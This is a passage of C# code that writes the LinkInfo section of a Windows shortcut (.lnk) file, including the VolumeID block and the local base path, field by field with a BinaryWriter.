        bw.Write((uint)0);                          // CommonNetworkRelativeLinkOffset (absent)
        bw.Write(commonSuffOff);                    // CommonPathSuffixOffset

        // VolumeID (17 bytes)
        bw.Write(volIdSize);
        bw.Write((uint)3);                          // DriveType: DRIVE_FIXED
        bw.Write((uint)0);                          // DriveSerialNumber
        bw.Write((uint)16);                         // VolumeLabelOffset
        bw.Write((byte)0);                          // null label

        // LocalBasePath (ANSI, null-terminated) + CommonPathSuffix (null)
        bw.Write(pathBytes);
        bw.Write((byte)0);
        bw.Write((byte)0);
    }
}
